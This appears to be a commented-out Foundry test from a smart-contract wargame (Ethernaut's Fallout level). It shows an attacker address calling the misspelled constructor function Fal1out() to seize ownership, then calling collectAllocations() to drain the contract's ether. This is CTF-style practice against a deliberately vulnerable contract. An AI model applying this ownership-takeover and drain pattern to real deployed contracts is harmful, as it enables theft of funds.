// //SPDX-License-Identifier: MIT
// pragma solidity ^0.8.0;

// import "forge-std/Test.sol";
// import "../../src/levels/Level02_Fallout.sol";

// contract Level02Test is Test {
//     Fallout public level;

//     address attacker = makeAddr("attacker");

//     function setUp() public {
//         level = new Fallout();
//         vm.deal(address(level), 1 ether);
//     }

//     function test_Exploit() public {
//         vm.startPrank(attacker);
//         //become owner
//         level.Fal1out();
//         //drain
//         level.collectAllocations();
//         vm.stopPrank();

//         assertEq(level.owner(), attacker, "attacker is not the owner");

//         assertEq(address(level).balance, 0, "Contract not drained!");
//     }
// }
